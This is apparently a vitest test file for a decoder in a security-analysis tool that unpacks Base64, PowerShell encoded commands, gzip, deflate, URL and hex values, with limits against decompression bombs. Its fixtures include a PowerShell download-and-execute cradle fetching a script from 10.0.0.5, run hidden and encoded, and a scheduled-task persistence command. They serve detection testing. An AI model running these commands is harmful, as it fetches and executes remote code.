import { deflateRawSync, gzipSync } from 'node:zlib';
import { describe, expect, it } from 'vitest';
import { decodeAll, DECODED_PARTS, decodings, encodedParts, SCANNED_LIMIT } from '../src/explore/decode';

const base64 = (text: string, encoding: BufferEncoding = 'utf8') => Buffer.from(text, encoding).toString('base64');
const SCRIPT = 'IEX (New-Object Net.WebClient).DownloadString("http://10.0.0.5/a.ps1")';

describe('encoded parts of a value', () => {
  it.each([
    ['powershell.exe -nop -w hidden -enc ' + base64(SCRIPT, 'utf16le'), 'powershell'],
    ['powershell -EncodedCommand ' + base64(SCRIPT, 'utf16le'), 'powershell'],
    ['powershell /ec ' + base64(SCRIPT, 'utf16le'), 'powershell'],
    ['echo ' + base64('hello world from zircolite, once more'), 'base64'],
    ['http://x/run?q=a%20b%3Fc%26d', 'url'],
    ['payload 48656c6c6f20576f726c642121212121', 'hex'],
  ])('finds %j as %s', (value, kind) => {
    expect(encodedParts(value).map((part) => part.kind)).toContain(kind);
  });

  it.each(['C:\\Program Files\\WindowsApps\\Microsoft.WindowsCalculator', 'powershell -nop -w hidden', 'ProgramFilesX86', '100% done', ''])(
    'finds nothing in %j',
    (value) => {
      expect(encodedParts(value)).toEqual([]);
    },
  );
});

describe('decoding', () => {
  it('reads a PowerShell encoded command as UTF-16LE', async () => {
    const [first] = await decodings('powershell.exe -nop -w hidden -enc ' + base64(SCRIPT, 'utf16le'));
    expect(first).toMatchObject({ label: 'PowerShell -EncodedCommand', text: SCRIPT });
  });

  it('reads Base64 as UTF-8 or UTF-16LE text, whichever it is', async () => {
    expect((await decodings(base64('hello world from zircolite, once more')))[0].text).toBe('hello world from zircolite, once more');
    expect((await decodings(base64(SCRIPT, 'utf16le')))[0].text).toBe(SCRIPT);
  });

  it('unpacks gzip and raw deflate payloads, as PowerShell droppers pack them', async () => {
    const gzipped = gzipSync(Buffer.from(SCRIPT)).toString('base64');
    expect((await decodings(`[Convert]::FromBase64String('${gzipped}')`))[0]).toMatchObject({ label: 'Base64, gzip', text: SCRIPT });
    const deflated = deflateRawSync(Buffer.from(SCRIPT)).toString('base64');
    expect((await decodings(`FromBase64String("${deflated}")`))[0]).toMatchObject({ label: 'Base64, deflate', text: SCRIPT });
  });

  it('decodes URL escapes and hex text', async () => {
    expect((await decodings('http://x/run?q=a%20b%3Fc%26d'))[0].text).toBe('http://x/run?q=a b?c&d');
    expect((await decodings('48656c6c6f20576f726c642121212121'))[0].text).toBe('Hello World!!!!!');
  });

  it.each([
    'schtasks /create /tn Updater /tr C:\\u.exe /sc onevent /ec Application /mo "*[System[EventID=1000]]"',
    'gpg -e RecipientKeyId01 file.txt',
    'mysql -e SELECTuserFROMmysql',
  ])('never reads another tool\'s -e argument as an encoded command: %j', async (value) => {
    expect((await decodings(value)).map((d) => d.label)).not.toContain('PowerShell -EncodedCommand');
  });

  it('still reads a short encoded command', async () => {
    expect((await decodings('powershell -enc ' + base64('whoami', 'utf16le')))[0]).toMatchObject({ label: 'PowerShell -EncodedCommand', text: 'whoami' });
  });

  it('keeps what a cut packed payload unpacked to, and says it was cut', async () => {
    const long = Array.from({ length: 4000 }, (_, i) => `Write-Output "line ${i} of the dropped script"`).join('\n');
    for (const [pack, label] of [[gzipSync, 'Base64, gzip, cut short'], [deflateRawSync, 'Base64, deflate, cut short']] as const) {
      const packed = pack(Buffer.from(long));
      const [first] = await decodings(packed.subarray(0, Math.floor(packed.length * 0.7)).toString('base64'));
      expect(first?.label).toBe(label);
      expect(first.text.length).toBeGreaterThan(1000);
      expect(long.startsWith(first.text)).toBe(true);
    }
  });

  it('keeps a packed payload followed by bytes that do not unpack', async () => {
    const packed = Buffer.concat([gzipSync(Buffer.from(SCRIPT)), Buffer.from([1, 2, 3, 4, 5, 6])]);
    expect((await decodings(packed.toString('base64')))[0]?.text).toBe(SCRIPT);
  });

  it('offers nothing for bytes that are not text', async () => {
    const random = Buffer.from(Array.from({ length: 48 }, (_, i) => (i * 97 + 13) % 256)).toString('base64');
    expect(await decodings(random)).toEqual([]);
  });

  it('rejects invalid RFC 1951 headers while decoding stored deflate-raw blocks', async () => {
    // Stored (BTYPE=00, BFINAL=1) block carrying ASCII text with valid LEN/NLEN complement.
    const body = Buffer.from('stored deflate block payload text!');
    const stored = Buffer.alloc(5 + body.length);
    stored[0] = 0x01;
    stored.writeUInt16LE(body.length, 1);
    stored.writeUInt16LE((~body.length) & 0xffff, 3);
    body.copy(stored, 5);
    expect((await decodings(stored.toString('base64')))[0]).toMatchObject({ label: 'Base64, deflate', text: body.toString('utf8') });

    // Corrupted NLEN fails the stored-block pre-check cleanly.
    const badStored = Buffer.from(stored);
    badStored.writeUInt16LE(0x1234, 3);
    expect(await decodings(badStored.toString('base64'))).toEqual([]);

    // Reserved BTYPE=11 (byte[0] & 6 === 6) is rejected cleanly.
    const reserved = Buffer.alloc(32, 0xaa);
    reserved[0] = 0x07;
    expect(await decodings(reserved.toString('base64'))).toEqual([]);

    // Pure SHA-256 hex noise produces no base64/deflate decodings while ASCII hex still decodes.
    expect(await decodings('e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855')).toEqual([]);
    expect(encodedParts('ab')).toEqual([]);
  });

  it('keeps a long decoding to its first 64 KiB, and says so', async () => {
    const long = 'A'.repeat(80_000);
    const [first] = await decodings(base64(long));
    expect(first.text).toHaveLength(65_536);
    expect(first.truncated).toBe(true);
  });

  it('decodes each part once, in order', async () => {
    const one = base64('first message, long enough to count');
    const two = base64('second message, long enough to count');
    expect((await decodings(`${one} and ${two} and ${one}`)).map((d) => d.text)).toEqual([
      'first message, long enough to count', 'second message, long enough to count',
    ]);
  });
});

describe('a value crafted to exhaust the page', () => {
  it('decodes at most a handful of parts', async () => {
    const parts = Array.from({ length: 40 }, (_, i) => base64(`message number ${i} long enough to be base64`)).join(' ');
    expect((await decodings(parts)).length).toBe(DECODED_PARTS);
  });

  it('stops unpacking once the value has unpacked a few MiB in all', async () => {
    const bombs = Array.from({ length: 10 }, (_, i) => gzipSync(Buffer.from(`${i}`.padEnd(1024 * 1024, 'A'))).toString('base64')).join(' ');
    expect((await decodings(bombs)).length).toBeLessThanOrEqual(4);
  });

  it('looks for encoded parts only near the start of a huge value', () => {
    const tail = base64('found only past the scanned part of the value');
    expect(encodedParts(`${'x '.repeat(SCANNED_LIMIT)}${tail}`)).toEqual([]);
  });
});

describe('what a crafted value keeps from being decoded', () => {
  it('is said, never left out silently', async () => {
    const many = Array.from({ length: 40 }, (_, i) => base64(`message number ${i} long enough to be base64`)).join(' ');
    expect((await decodeAll(many)).incomplete).toEqual([expect.stringMatching(/24 more encoded-looking parts were not tried/)]);
    const bombs = Array.from({ length: 10 }, (_, i) => gzipSync(Buffer.from(`${i}`.padEnd(1024 * 1024, 'A'))).toString('base64')).join(' ');
    expect((await decodeAll(bombs)).incomplete).toContainEqual(expect.stringMatching(/stopped after 4 MiB/));
    expect((await decodeAll(`${'x '.repeat(SCANNED_LIMIT)}`)).incomplete).toEqual([expect.stringMatching(/first 512 KiB/)]);
    expect((await decodeAll(base64('a plain message, long enough to count'))).incomplete).toEqual([]);
  });

  it('tries an encoded command before the junk in front of it', async () => {
    const junk = Array.from({ length: 80 }, (_, i) => Buffer.from(Array.from({ length: 24 }, (_, k) => (i * 31 + k * 7) % 256)).toString('base64')).join(' ');
    const [first] = await decodings(`${junk} powershell -enc ${base64(SCRIPT, 'utf16le')}`);
    expect(first).toMatchObject({ label: 'PowerShell -EncodedCommand', text: SCRIPT });
  });
});
